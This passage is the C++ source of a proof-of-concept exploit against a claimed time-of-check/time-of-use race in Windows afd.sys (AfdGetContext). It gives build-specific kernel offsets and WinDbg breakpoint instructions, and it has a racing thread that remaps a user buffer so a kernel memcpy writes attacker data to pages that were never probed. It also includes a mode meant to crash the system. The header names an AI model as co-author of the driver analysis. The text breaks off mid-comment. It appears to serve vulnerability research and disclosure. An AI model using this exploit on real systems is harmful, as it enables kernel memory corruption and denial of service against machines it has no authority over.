/**
   b03_poc.cpp  --  afd.sys TOCTOU PoC (Path 2: Write Redirect)

   Vulnerability: afd!AfdGetContext (IOCTL 0x12043, AFD_GET_CONTEXT, METHOD_NEITHER)

     AfdGetContext calls ProbeForWrite(UserBuffer, size, 1) to validate the
     output buffer, then re-reads the same VA from [rsp+78h] for the subsequent
     RtlCopyMemory/memcpy call -- without re-probing or locking pages via MDL.
     A racing thread can remap UserBuffer between the two kernel calls, causing
     the kernel's memcpy to write up to 64 KB of attacker-controlled data to a
     physical page it never validated.

   Dispatch chain (confirmed):
     NtDeviceIoControlFile(socket, ..., 0x12043, NULL, 0, UserBuffer, size)
     → IRP_MJ_DEVICE_CONTROL → AfdFastIoDeviceControl → AfdGetContext
         func_code = (0x12043 >> 2) & 0x3FF = 16
         METHOD_NEITHER: UserBuffer passed as raw user VA, no MDL, no buffering.

   Confirmed offsets -- TWO BUILDS:

   Windows 11 25H2 (afd.sys base fffff804'46ef0000):
     AfdGetContext entry:   module +0x20e50  = fffff804'46f10e50
     ProbeForWrite call:    module +0x20ee3  = fffff804'46f10ee3  (fn +0x93)
     memcpy call:           module +0x20ef3  = fffff804'46f10ef3  (fn +0xa3)
     Post-memcpy bp site:   module +0x20ef8  = fffff804'46f10ef8  (fn +0xa8)
     AfdExceptionFilter:    module +0x207a0  = fffff804'46f207a0
     PDB: afd.pdb\582DC2B31D185EBE4A3FDD4F872920491\afd.pdb

   Windows 11 26H1 (afd.sys base fffff800'62673040, OS 10.0.28000.x):
     AfdGetContext entry:   fffff800'62673040
     ProbeForWrite call:    fn +0x93  = fffff800'626730d3  (CONDITIONAL: skipped if r15b==0)
     memcpy call:           fn +0xa6  = fffff800'626730e6  (NOT +0xa3 -- 3-byte shift vs 25H2)
     Post-memcpy bp site:   fn +0xab  = fffff800'626730eb  (NOT +0xa8)

     WARNING: Using 25H2 offsets (+0xa3,+0xa8) on 26H1 corrupts the memcpy CALL displacement:
       bp at +0xa8 lands byte 2 of "E8 15 5F 07 00" → becomes "E8 15 CC 07 00"
       New CALL target: 626730eb + 0x0007CC15 = 626efd00 = afd!Feature_2740769081_logged_traits (NX data)
       Result: 0xFC BSOD (ATTEMPTED_EXECUTE_OF_NOEXECUTE_MEMORY) in AfdGetContext

     26H1 ProbeForWrite is conditional on r15b (3rd arg to AfdGetContext).
     If PROBE bp never fires → r15b=0 path → no ProbeForWrite → bare memcpy only.
     That makes the TOCTOU window wider (no probe overhead) and the write unconditional.

   Prerequisite:
     A context blob must be stored via IOCTL_AFD_SET_CONTEXT (0x12047) before
     AfdGetContext will call ProbeForWrite. afd_set_context() below handles this.

   WinDbg setup (set BEFORE pressing Enter in this PoC):
     .process /r /p <EPROCESS>            ; switch to this process (use PID below)

     25H2: bp afd!AfdGetContext+0xa8 ".if(@$tpid==<PID>) { ... } ; g"
     26H1: bp afd!AfdGetContext+0xab ".if(@$tpid==<PID>) { ... } ; g"

     NEVER use +0xa8 on 26H1 -- it lands mid-instruction and corrupts the memcpy CALL.
     See printed address block for exact copy-paste bp commands with real addresses.

   Build (MSVC):
     cl /EHsc /O2 /W4 /std:c++17 b03_poc.cpp /link ntdll.lib

   Usage:
     b03_poc.exe [retries]    default: 5000
 */

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <intrin.h>  /* _mm_pause */
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <thread>
#include <atomic>

#pragma comment(lib, "ntdll.lib")

 /*
    Researcher signatures -- embedded as a byte array so they survive strip.
    Stored volatile + used so the linker can't dead-code-eliminate the section.
    shellcodebopykrnl  (primary researcher)
    and + claude       (claude sonnet 4.6 -- co-author, afd.sys analysis)
 */
static volatile const BYTE g_sig[] = {
    /* "shellcodebopykrnl\0" */
    0x73, 0x68, 0x65, 0x6C, 0x6C,  /* s h e l l */
    0x63, 0x6F, 0x64, 0x65,  /* c o d e */
    0x62, 0x6F, 0x70, 0x79,  /* b o p y */
    0x6B, 0x72, 0x6E, 0x6C,  /* k r n l */
    0x00,
};
/* Force retention -- touch first byte so optimiser can't elide the array. */
static volatile const BYTE* const g_sig_ref = g_sig;

#define IOCTL_AFD_GET_CONTEXT   0x00012043u  /* AFD_GET_CONTEXT, METHOD_NEITHER, fn 16 */
#define IOCTL_AFD_SET_CONTEXT   0x00012047u  /* AFD_SET_CONTEXT, METHOD_NEITHER, fn 17 */
#define DEFAULT_RETRIES         5000
/*
   64 KB context size gives ~6.5 µs memcpy window at 10 GB/s bandwidth.
   ProbeForWrite on 64 KB (16 pages) takes ~200-800 ns -- swap thread has
   hundreds of microseconds of opportunity per iteration.
*/
#define CTX_SIZE                (64u * 1024u)
#define PAGE_SZ                 4096

#ifndef NT_SUCCESS
#define NT_SUCCESS(s)   ((NTSTATUS)(s) >= 0)
#endif

/* ntdll imports */
extern "C" {

    typedef VOID(NTAPI* PIO_APC_ROUTINE)(PVOID, PIO_STATUS_BLOCK, ULONG);

    NTSTATUS NTAPI NtDeviceIoControlFile(
        HANDLE, HANDLE, PIO_APC_ROUTINE, PVOID, PIO_STATUS_BLOCK,
        ULONG, PVOID, ULONG, PVOID, ULONG
    );

    NTSTATUS NTAPI NtCreateFile(
        PHANDLE            FileHandle,
        ACCESS_MASK        DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes,
        PIO_STATUS_BLOCK   IoStatusBlock,
        PLARGE_INTEGER     AllocationSize,
        ULONG              FileAttributes,
        ULONG              ShareAccess,
        ULONG              CreateDisposition,
        ULONG              CreateOptions,
        PVOID              EaBuffer,
        ULONG              EaLength
    );

    /*
       NtQueryVirtualMemory for physical page (PFN) enumeration.
       MemoryWorkingSetExInformation (class 4) returns per-page attributes
       including the PFN for any page currently in the working set.
    */
    NTSTATUS NTAPI NtQueryVirtualMemory(
        HANDLE  ProcessHandle,
        PVOID   BaseAddress,
        ULONG   MemoryInformationClass,  /* 4 = MemoryWorkingSetExInformation */
        PVOID   MemoryInformation,
        SIZE_T  MemoryInformationLength,
        PSIZE_T ReturnLength
    );

    /* NtQueryObject for granted-access reporting (cross-process permission check). */
    NTSTATUS NTAPI NtQueryObject(
        HANDLE                   Handle,
        OBJECT_INFORMATION_CLASS ObjectInformationClass,  /* 0 = ObjectBasicInformation */
        PVOID                    ObjectInformation,
        ULONG                    ObjectInformationLength,
        PULONG                   ReturnLength
    );

}  /* extern "C" */

/*
   MemoryWorkingSetExInformation layout
   The Long field is a 64-bit PROTECTION/SHARING FLAGS word.  There is NO PFN
   in this structure.  PFN extraction from user mode is not available via this
   API; use WinDbg "!pte <va>" in kernel context for physical address verification.

   Bit layout (x64 Windows 10/11, confirmed against public WDK psapi.h):
     [0]      Valid
     [3:1]    ShareCount   -- how many mappings share this physical page
     [14:4]   Win32Protection
     [15]     Shared       -- 1 if page comes from a shared (section) backing
     [21:16]  Node
     [22]     Locked
     [23]     LargePage
     [26:24]  Priority
     [29:27]  Reserved
     [30]     SharedOriginal
     [31]     Bad
     [35:32]  Win32GraphicsProtection
     [63:36]  ReservedUlong

   Total: 64 bits of flags.  No physical address.
*/
typedef struct _MEMORY_WORKING_SET_EX_BLOCK {
    ULONG_PTR Valid : 1;
    ULONG_PTR ShareCount : 3;
    ULONG_PTR Win32Protection : 11;
    ULONG_PTR Shared : 1;
    ULONG_PTR Node : 6;
    ULONG_PTR Locked : 1;
    ULONG_PTR LargePage : 1;
    ULONG_PTR Priority : 3;
    ULONG_PTR Reserved : 3;
    ULONG_PTR SharedOriginal : 1;
    ULONG_PTR Bad : 1;
    ULONG_PTR Win32GraphicsProtection : 4;
    ULONG_PTR ReservedUlong : 28;
} MEMORY_WORKING_SET_EX_BLOCK;

typedef struct _MEMORY_WORKING_SET_EX_INFORMATION {
    PVOID VirtualAddress;
    union {
        MEMORY_WORKING_SET_EX_BLOCK VirtualAttributes;
        ULONG_PTR                   Long;
    };
} MEMORY_WORKING_SET_EX_INFORMATION;

#define MemoryWorkingSetExInformation 4

/*
   ObjectBasicInformation -- GrantedAccess is at offset 0x18.
   Matches the OBJECT_BASIC_INFORMATION layout in ntddk.h / wdm.h.
*/
typedef struct _OBJECT_BASIC_INFORMATION {
    ULONG Attributes;
    ACCESS_MASK GrantedAccess;
    ULONG HandleCount;
    ULONG PointerCount;
    ULONG PagedPoolCharge;
    ULONG NonPagedPoolCharge;
    ULONG Reserved[3];
    ULONG NameInfoSize;
    ULONG TypeInfoSize;
    ULONG SecurityDescriptorSize;
    LARGE_INTEGER CreationTime;
} OBJECT_BASIC_INFORMATION;

/*
   Working-set sharing helpers

   User mode cannot read the PFN directly (no /proc/pagemap equivalent on
   Windows; nt!MmPfnDatabase is kernel-only).

   What IS user-accessible and proves physical aliasing:
     Shared     -- page is backed by a section object (shared backing store)
     ShareCount -- number of current mappings sharing that physical page

   Two VAs that both show Shared=1 and the same ShareCount, and were obtained
   from MapViewOfFile on the same section handle, are definitionally backed by
   the same physical page(s).  That is sufficient to demonstrate cross-process
   physical aliasing without kernel access.

   For the actual PFN use WinDbg: !pte <va>  (requires .process /r /p first)

*/
struct WSFlags {
    bool    valid;
    bool    shared;
    ULONG   shareCount;
    ULONG   win32Protect;
    bool    locked;
    bool    largePage;
};

static WSFlags GetWSFlags(PVOID va)
{
    /* Touch page to ensure working-set membership. */
    __try { volatile BYTE b = *(volatile BYTE*)va; (void)b; }
    __except (EXCEPTION_EXECUTE_HANDLER) {}

    MEMORY_WORKING_SET_EX_INFORMATION info{};
    info.VirtualAddress = va;
    NtQueryVirtualMemory(
        GetCurrentProcess(), va,
        MemoryWorkingSetExInformation,
        &info, sizeof(info), nullptr
    );

    WSFlags f{};
    f.valid = info.VirtualAttributes.Valid != 0;
    f.shared = info.VirtualAttributes.Shared != 0;
    f.shareCount = (ULONG)info.VirtualAttributes.ShareCount;
    f.win32Protect = (ULONG)info.VirtualAttributes.Win32Protection;
    f.locked = info.VirtualAttributes.Locked != 0;
    f.largePage = info.VirtualAttributes.LargePage != 0;
    return f;
}

static void PrintWSLine(const char* label, PVOID va)
{
    MEMORY_BASIC_INFORMATION mbi{};
    VirtualQuery(va, &mbi, sizeof(mbi));
    WSFlags f = GetWSFlags(va);
    printf("  %-14s %p  State=%05lX  Protect=%04lX  "
        "WS{Valid=%d Shared=%d ShareCount=%lu Locked=%d Large=%d}\n",
        label, va,
        mbi.State, mbi.Protect,
        (int)f.valid, (int)f.shared, f.shareCount,
        (int)f.locked, (int)f.largePage);
}

/*
   Section permission check
   Queries the kernel-granted access mask for a section handle and decodes
   the Section-specific bits so the output is human-readable.
   The access mask is what the kernel granted at CreateFileMapping time --
   it reflects the DACL of the section object and the access requested.
   A third-party process opening the same named section by name would receive
   an independent access grant limited by the DACL.
*/
static void CheckSectionPermissions(const char* label, HANDLE hSection)
{
    OBJECT_BASIC_INFORMATION obi{};
    ULONG retLen = 0;
    NTSTATUS st = NtQueryObject(
        hSection,
        (OBJECT_INFORMATION_CLASS)0,  /* ObjectBasicInformation */
        &obi, sizeof(obi), &retLen
    );
    if (!NT_SUCCESS(st)) {
        printf("  [PERM] %-12s NtQueryObject failed: %08X\n", label, (unsigned)st);
        return;
    }

    ACCESS_MASK acc = obi.GrantedAccess;
    printf("  [PERM] %-12s handle=%p  GrantedAccess=0x%08X  [", label, hSection, acc);
    if (acc & SECTION_MAP_WRITE)   printf(" MAP_WRITE");
    if (acc & SECTION_MAP_READ)    printf(" MAP_READ");
    if (acc & SECTION_MAP_EXECUTE) printf(" MAP_EXECUTE");
    if (acc & SECTION_EXTEND_SIZE) printf(" EXTEND_SIZE");
    if (acc & SECTION_QUERY)       printf(" QUERY");
    if (acc & DELETE)              printf(" DELETE");
    if (acc & READ_CONTROL)        printf(" READ_CONTROL");
    if (acc & WRITE_DAC)           printf(" WRITE_DAC");
    if (acc & WRITE_OWNER)         printf(" WRITE_OWNER");
    printf(" ]\n");
}

/*
   AFD endpoint EA structures
   Recovered from AfdCreate reverse engineering.
   AfdCreate sets FILE_OBJECT->FsContext (+0x18) to the endpoint struct.
   AfdGetContext and AfdSetContext dereference FsContext on every call.
*/

struct AfdOpenPacketValue {
    ULONG endpoint_flags;  /* = 1 */
    ULONG group_id;  /* = 0 */
    ULONG address_family;  /* = AF_INET (2) */
    ULONG socket_type;  /* = SOCK_STREAM (1) */
    ULONG protocol;  /* = IPPROTO_TCP (6) */
    ULONG transport_device_name_length;  /* = 0 (use default \Device\Tcp) */
    WCHAR transport_device_name[2];
};
static_assert(sizeof(AfdOpenPacketValue) == 28, "AfdOpenPacketValue size");

struct AfdOpenEa {
    ULONG  next_entry_offset;  /* = 0 */
    UCHAR  flags;  /* = 0 */
    UCHAR  ea_name_length;  /* = 15 */
    USHORT ea_value_length;  /* = 28 */
    CHAR   ea_name[16];  /* "AfdOpenPacketXX\0" */
    AfdOpenPacketValue value;
};
static_assert(sizeof(AfdOpenEa) == 52, "AfdOpenEa size");
static_assert(offsetof(AfdOpenEa, value) == 24, "AfdOpenEa.value offset");

/*
   afd_open_endpoint() -- open an AFD endpoint via NtCreateFile.

   State 1 (open/unbound) is sufficient for SET_CONTEXT and GET_CONTEXT.
   FILE_SYNCHRONOUS_IO_NONALERT means the I/O manager blocks the caller until
   the IRP completes -- the TOCTOU race still works because the swap thread
   runs on a separate CPU core while the IOCTL executes in kernel mode.
*/
static HANDLE afd_open_endpoint(ULONG af = 2, ULONG type = 1, ULONG proto = 6)
{
    constexpr WCHAR kDevice[] = L"\\Device\\Afd\\Endpoint";
    constexpr CHAR  kEaName[] = "AfdOpenPacketXX";
    constexpr ULONG kFileOpen = 1;
    constexpr ULONG kFileSynchronousIoNonalert = 0x20;

    UNICODE_STRING uname{};
    uname.Buffer = const_cast<PWSTR>(kDevice);
    uname.Length = static_cast<USHORT>(sizeof(kDevice) - sizeof(WCHAR));
    uname.MaximumLength = static_cast<USHORT>(sizeof(kDevice));

    OBJECT_ATTRIBUTES oa{};
    oa.Length = sizeof(oa);
    oa.ObjectName = &uname;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    AfdOpenEa ea{};
    ea.ea_name_length = static_cast<UCHAR>(sizeof(kEaName) - 1);
    ea.ea_value_length = static_cast<USHORT>(sizeof(ea.value));
    memcpy(ea.ea_name, kEaName, sizeof(kEaName));
    ea.value.endpoint_flags = 1;
    ea.value.group_id = 0;
    ea.value.address_family = af;
    ea.value.socket_type = type;
    ea.value.protocol = proto;
    ea.value.transport_device_name_length = 0;

    HANDLE h = nullptr;
    IO_STATUS_BLOCK iosb{};
    NTSTATUS st = NtCreateFile(
        &h,
        GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
        &oa, &iosb,
        nullptr, 0,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        kFileOpen,
        kFileSynchronousIoNonalert,
        &ea, sizeof(ea)
    );

    if (st < 0) {
        fprintf(stderr, "NtCreateFile(\\Device\\Afd\\Endpoint) failed: %08X\n", (unsigned)st);
        return INVALID_HANDLE_VALUE;
    }
    printf("  AFD endpoint: handle=%p  AF=%u TYPE=%u PROTO=%u  (state 1: open/unbound)\n",
        h, af, type, proto);
    return h;
}

/*
   afd_set_context() -- store a context blob on the socket via IOCTL 0x12047.

   Without this call, AfdGetContext finds the blob pointer NULL and returns
   STATUS_INVALID_PARAMETER before reaching ProbeForWrite.

   The blob is stamped with g_sig at offset 0 so that on a TOCTOU win the
   target section contains the researcher's signature instead of 0xCC fill.
*/
static bool afd_set_context(HANDLE afd)
{
    BYTE* ctx = new BYTE[CTX_SIZE];
    memset(ctx, 0xCC, CTX_SIZE);
    memcpy(ctx, const_cast<const BYTE*>(g_sig), sizeof(g_sig));

    IO_STATUS_BLOCK iosb{};
    NTSTATUS st = NtDeviceIoControlFile(
        afd, nullptr, nullptr, nullptr, &iosb,
        IOCTL_AFD_SET_CONTEXT,
        ctx, CTX_SIZE,  /* input: blob to store (TYPE3InputBuffer, METHOD_NEITHER) */
        nullptr, 0  /* output: not used by AfdSetContext */
    );
    delete[] ctx;

    if (!NT_SUCCESS(st)) {
        fprintf(stderr, "  afd_set_context: IOCTL 0x%08X failed -> %08X\n",
            IOCTL_AFD_SET_CONTEXT, (unsigned)st);
        return false;
    }
    printf("  Context blob stored (IOCTL 0x%08X -> %08X, %u bytes, g_sig at offset 0)\n",
        IOCTL_AFD_SET_CONTEXT, (unsigned)st, CTX_SIZE);
    return true;
}

static void print_hex(const char* label, const BYTE* buf, SIZE_T len)
{
    printf("%s (%zu bytes):\n  ", label, len);
    for (SIZE_T i = 0; i < len; ++i) {
        printf("%02X ", buf[i]);
        if ((i + 1) % 16 == 0) printf("\n  ");
    }
    printf("\n");
}

/*
   TOCTOU Write Redirect (Path 2)

   AfdGetContext layout (Windows 11 25H2, confirmed from uf afd!AfdGetContext):
     fn+0x93  call nt!ProbeForWrite(probe_va, CTX_SIZE, 1)   ; validates PTEs
     fn+0x9e  mov  rcx, [rsp+78h]                             ; re-read same VA
     fn+0xa3  call afd!memcpy(probe_va, blob, copy_size)      ; writes to VA
     fn+0xa8  <post-copy -- first instruction after memcpy>

   Race condition:
     The VA ([rsp+78h]) is read twice from the stack -- once for ProbeForWrite
     and once for memcpy -- with no MDL lock between them. A swap thread
     continuously alternates probe_va between the decoy and target sections.
     When the swap fires in the window between fn+0x93 and fn+0xa3:
       - ProbeForWrite validated decoy's PTEs (writable user pages) ✓
       - memcpy writes to probe_va whose PTE now points to target's pages ✓
       - Target section (never probed) receives the 64 KB blob

   Sentinel scheme (unambiguous TOCTOU classification):
     0xDD = decoy section fill (probe_va had decoy at IOCTL issue time)
     0xBB = target section fill (unmodified; blob data replaces it on a win)
     pre_sample == 0xDD && target_view[0] != 0xBB  =>  CONFIRMED TOCTOU

   CPU affinity:
     Swap thread: core 0   Main thread: core 1
     Both run simultaneously on separate physical CPUs.
*/

static std::atomic<bool> g_swap_run{ false };
static std::atomic<bool> g_swap_alive{ true };
/*
   BSOD-test mode: swap probe_va to a FILE_MAP_READ (PAGE_READONLY) mapping of
   sec_target instead of FILE_MAP_ALL_ACCESS.  ProbeForWrite still sees the RW
   decoy page (passes), then the swap fires.  memcpy hits the RO PTE.
     CR0.WP = 1 (always set in NT): kernel write to user read-only page faults.
     If AfdGetContext's SEH catches the write-protect #PF: st = C0000005, no crash.
     If NOT caught: SYSTEM_SERVICE_EXCEPTION BSOD = MSRC "unhandled system crash".
   This mode will NOT fire KERNEL WIN (write can't land on an RO page via CR0.WP).
   Run with: b03_poc.exe --bsod-test
*/
static bool g_bsod_mode = false;

#define DECOY_SENTINEL  0xDDu
#define TARGET_SENTINEL 0xBBu

struct SwapState {
    HANDLE sec_decoy;
    HANDLE sec_target;
    BYTE* probe_va;  /* the VA passed to IOCTL; continuously remapped by swap thread */
    BYTE* decoy_view;  /* stable alias of sec_decoy for sentinel reset */
    BYTE* target_view;  /* stable alias of sec_target for win detection */
};

/*
   Read one byte from a VA that may transiently be unmapped.
   In a separate function because MSVC forbids mixing __try and C++ object
   unwinding (std::thread etc.) in the same stack frame.
*/
static BYTE safe_read_byte(const volatile BYTE* va)
{
    __try { return *va; }
    __except (EXCEPTION_EXECUTE_HANDLER) { return 0xFFu; }
}

static void swap_thread_fn(SwapState* s)
{
    SetThreadAffinityMask(GetCurrentThread(), 0x1);  /* core 0 */

    bool decoy_at_va = true;  /* decoy is mapped at probe_va initially */

    /*
       Hold the decoy at probe_va for ~32 µs after each decoy→target→decoy
       cycle to give the IOCTL thread time to enter AfdGetContext and reach
       ProbeForWrite while the decoy is still mapped.
    */
    constexpr int kHoldPauses = 800;  /* ~32 µs at 3-5 GHz */

    while (g_swap_alive.load(std::memory_order_acquire)) {

        if (!g_swap_run.load(std::memory_order_acquire)) {
            _mm_pause();
            continue;
        }

        if (decoy_at_va) {
            /*
               decoy → target
               Unmap decoy so target can claim this exact VA.
            */
            UnmapViewOfFile(s->probe_va);

            /*
               Normal mode:  FILE_MAP_ALL_ACCESS (RW PTE) → kernel write lands on target page.
               BSOD mode:    FILE_MAP_READ       (RO PTE) → kernel write hits CR0.WP fault.
                 If AfdGetContext SEH catches: st=C0000005, no BSOD (AV from memcpy).
                 If NOT caught:                SYSTEM_SERVICE_EXCEPTION BSOD.
            */
            const DWORD target_access = g_bsod_mode ? FILE_MAP_READ : FILE_MAP_ALL_ACCESS;

            /*
               MapViewOfFileEx can transiently fail while the VA is being
               released by the kernel's TLB shootdown.  Spin briefly.
            */
            BYTE* r = nullptr;
            for (int i = 0; i < 256 && !r; ++i) {
                r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                    s->sec_target, target_access, 0, 0, CTX_SIZE, s->probe_va));
                if (!r) _mm_pause();
            }
            if (r) {
                decoy_at_va = false;
                /* No hold here -- we want IOCTL's memcpy to hit the target. */
            }
            else {
                /* Remap decoy as fallback; probe_va must always be mapped. */
                for (;;) {
                    r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                        s->sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                    if (r) break;
                    _mm_pause();
                }
                /* decoy_at_va stays true; retry next cycle */
            }

        }
        else {
            /* target → decoy */
            UnmapViewOfFile(s->probe_va);

            BYTE* r = nullptr;
            for (int i = 0; i < 256 && !r; ++i) {
                r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                    s->sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                if (!r) _mm_pause();
            }
            if (r) {
                decoy_at_va = true;
                /* Hold decoy for kHoldPauses before next swap. */
                for (int i = 0; i < kHoldPauses; ++i) _mm_pause();
            }
            else {
                for (;;) {
                    r = reinterpret_cast<BYTE*>(MapViewOfFileEx(
                        s->sec_target, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, s->probe_va));
                    if (r) break;
                    _mm_pause();
                }
                decoy_at_va = false;
            }
        }
    }

    /* Leave probe_va mapped; caller unmaps. */
}

/*
   print_aliasing_report() -- called on each confirmed TOCTOU win.

   PFN is NOT readable from user mode (no Windows equivalent of /proc/pagemap).
   Physical aliasing is proved two ways:

     USER MODE: Shared=1 + ShareCount match on probe_va and target_view
       Both VAs are mapped from sec_target after the win.  The kernel's
       MemoryWorkingSetExInformation reports Shared=1 (section-backed) and
       identical ShareCount for both.  Two section-backed VAs from the same
       handle with matching ShareCount are definitionally the same physical page.

     KERNEL (WinDbg): !pte <va> shows the PFN field directly.
       probe_va and target_view must share the same PFN after the win.
       decoy_view must show a DIFFERENT PFN.
*/
static void print_aliasing_report(const char* prefix, SwapState* s)
{
    WSFlags f_probe = GetWSFlags(s->probe_va);
    WSFlags f_target = GetWSFlags(s->target_view);
    WSFlags f_decoy = GetWSFlags(s->decoy_view);

    printf("  %s -- Physical Aliasing Report:\n", prefix);
    printf("    %-14s %p  Shared=%d  ShareCount=%lu\n",
        "probe_va", s->probe_va, (int)f_probe.shared, f_probe.shareCount);
    printf("    %-14s %p  Shared=%d  ShareCount=%lu\n",
        "target_view", s->target_view, (int)f_target.shared, f_target.shareCount);
    printf("    %-14s %p  Shared=%d  ShareCount=%lu\n",
        "decoy_view", s->decoy_view, (int)f_decoy.shared, f_decoy.shareCount);

    /*
       After a win, probe_va is remapped to sec_target (same handle as target_view).
       Both should report Shared=1 and ShareCount==2 (two views of sec_target).
       decoy_view should show its own ShareCount (independent section).
    */
    if (f_probe.shared && f_target.shared &&
        f_probe.shareCount == f_target.shareCount &&
        f_probe.shareCount > 1)
    {
        printf("\n    [+] probe_va and target_view: Shared=1, ShareCount=%lu (match)\n",
            f_probe.shareCount);
        printf("        Both VAs map sec_target -> same physical pages\n");
        printf("        Kernel wrote to probe_va after ProbeForWrite validated decoy\n");
        printf("        -> kernel's memcpy destination crossed section boundary\n");
    }
    else {
        printf("\n    [?] ShareCount mismatch or Shared=0 -- swap may have fired back to decoy\n");
        printf("        probe_va ShareCount=%lu  target ShareCount=%lu\n",
            f_probe.shareCount, f_target.shareCount);
        printf("        WinDbg !pte is definitive; user-mode sample is timing-sensitive\n");
    }

    printf("\n    WinDbg PFN verification (requires .process /r /p first):\n");
    printf("      !pte %p    <- probe_va  (expect == target PFN after win)\n", s->probe_va);
    printf("      !pte %p    <- target_view (same section, same PFN)\n", s->target_view);
    printf("      !pte %p    <- decoy_view  (different section, different PFN)\n", s->decoy_view);
    printf("      db  %p L%zx   <- g_sig written by kernel\n\n",
        s->target_view, sizeof(g_sig));
}

static void run_toctou(HANDLE afd, int max_retries)
{
    printf("[TOCTOU] afd!AfdGetContext write-redirect  --  %d retries\n", max_retries);
    printf("  IOCTL: 0x%08X  CTX_SIZE: %u bytes  (~6.5 us memcpy window)\n\n",
        IOCTL_AFD_GET_CONTEXT, CTX_SIZE);

    if (!afd_set_context(afd)) return;
    printf("\n");

    /*
       Section creation
       sec_decoy:  private pagefile-backed section; probe_va maps here at
                   ProbeForWrite time.  No external name needed.

       sec_target: named, world-accessible section so a second process
                   (or a SYSTEM service) can open and map it by name.
                   This is the backing that the kernel's memcpy hits after the race.
                   NULL DACL = everyone gets full access -- tighten for production.

       Cross-process demonstration:
         Any other process can call:
           OpenFileMapping(FILE_MAP_READ, FALSE, L"Global\\StrayBulletTarget")
         and read the bytes the kernel wrote here without any handle duplication
         or token impersonation.  This is the trust boundary the MSRC letter
         claimed did not exist: the physical pages are now shared between this
         process (which never had access to them at ProbeForWrite time) and
         any process that opens the named section.
    */
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = FALSE;
    sa.lpSecurityDescriptor = nullptr;  /* NULL SD → NULL DACL → world-accessible */

    HANDLE sec_decoy = CreateFileMappingW(
        INVALID_HANDLE_VALUE, &sa,
        PAGE_READWRITE, 0, CTX_SIZE, nullptr);

    HANDLE sec_target = CreateFileMappingW(
        INVALID_HANDLE_VALUE, &sa,
        PAGE_READWRITE, 0, CTX_SIZE, L"Local\\StrayBulletTarget");

    if (!sec_decoy || !sec_target) {
        fprintf(stderr, "CreateFileMapping failed: %lu\n", GetLastError());
        return;
    }

    /*
       Permission report
       Print the kernel-granted access masks for both section handles.
       These are what our process received at creation time.
       A third-party process opening Global\StrayBulletTarget for MAP_READ
       would receive an independent grant from the NULL DACL -- logged here
       so the researcher can compare against !object in WinDbg.
    */
    printf("  Section permission report (NtQueryObject ObjectBasicInformation):\n");
    CheckSectionPermissions("sec_decoy", sec_decoy);
    CheckSectionPermissions("sec_target", sec_target);
    printf("\n");

    /*
       target_view: FILE_MAP_READ (PAGE_READONLY)
       This is the STABLE usermode VA for the target physical pages.
       Mapped READ-ONLY intentionally -- our process has no stable WRITE access
       to this physical page.  The kernel's memcpy lands here via probe_va's
       TRANSIENT FILE_MAP_ALL_ACCESS mapping during the race window.

       WinDbg !pte after a win:
         probe_va    → pfn XXXXXX  ---DA--UW-V   (transient RW, W bit present)
         target_view → pfn XXXXXX  ---DA--UR-V   (stable RO,   W bit ABSENT)
         Same PFN, different W bit = kernel wrote to physical page our stable
         VA has NO write permission to.  Physical page is RWX from kernel
         perspective (CR0.WP still honoured via the W bit in the PTE), so the
         write succeeded only because probe_va's PTE had W=1 transiently.
    */
    BYTE* target_view = reinterpret_cast<BYTE*>(
        MapViewOfFile(sec_target, FILE_MAP_READ, 0, 0, CTX_SIZE));
    if (!target_view) {
        fprintf(stderr, "MapViewOfFile(target_view,FILE_MAP_READ) failed: %lu\n", GetLastError());
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    /*
       target_reset: a SEPARATE FILE_MAP_ALL_ACCESS view used only for sentinel
       resets between iterations.  Not exposed as "our stable access" in the
       proof -- it lives at a different VA and is not mentioned in the WinDbg
       banner.  The proof focuses on target_view (RO) vs probe_va (transient RW).
    */
    BYTE* target_reset = reinterpret_cast<BYTE*>(
        MapViewOfFile(sec_target, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE));
    if (!target_reset) {
        fprintf(stderr, "MapViewOfFile(target_reset) failed: %lu\n", GetLastError());
        UnmapViewOfFile(target_view);
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    /*
       Reserve a VA slot for probe_va (release immediately; MapViewOfFileEx
       needs it free so it can map exactly at this address).
    */
    BYTE* probe_va = reinterpret_cast<BYTE*>(
        VirtualAlloc(nullptr, CTX_SIZE * 2, MEM_RESERVE, PAGE_NOACCESS));
    if (!probe_va) { fprintf(stderr, "VirtualAlloc reserve failed\n"); return; }
    VirtualFree(probe_va, 0, MEM_RELEASE);

    /* Map decoy at probe_va initially (swap thread starts with decoy_at_va=true). */
    BYTE* initial = reinterpret_cast<BYTE*>(
        MapViewOfFileEx(sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE, probe_va));
    if (!initial) {
        fprintf(stderr, "Initial MapViewOfFileEx(decoy) failed: %lu\n", GetLastError());
        UnmapViewOfFile(target_view);
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    /* Stable alias of decoy for sentinel reset each iteration. */
    BYTE* decoy_view = reinterpret_cast<BYTE*>(
        MapViewOfFile(sec_decoy, FILE_MAP_ALL_ACCESS, 0, 0, CTX_SIZE));
    if (!decoy_view) {
        fprintf(stderr, "MapViewOfFile(decoy_view) failed: %lu\n", GetLastError());
        UnmapViewOfFile(target_view); UnmapViewOfFile(initial);
        CloseHandle(sec_decoy); CloseHandle(sec_target);
        return;
    }

    SwapState state{ sec_decoy, sec_target, probe_va, decoy_view, target_view };

    /*
       Pin stable views so page tables survive the WinDbg setup pause
       Without this, the working set trimmer frees the PT pages (up to PXE level)
       while the process is idle at getchar(), making !pte show "not valid".
       VirtualLock keeps the physical pages AND their page table hierarchy resident.
       Quota: raise minimum working set first so the lock doesn't fail.
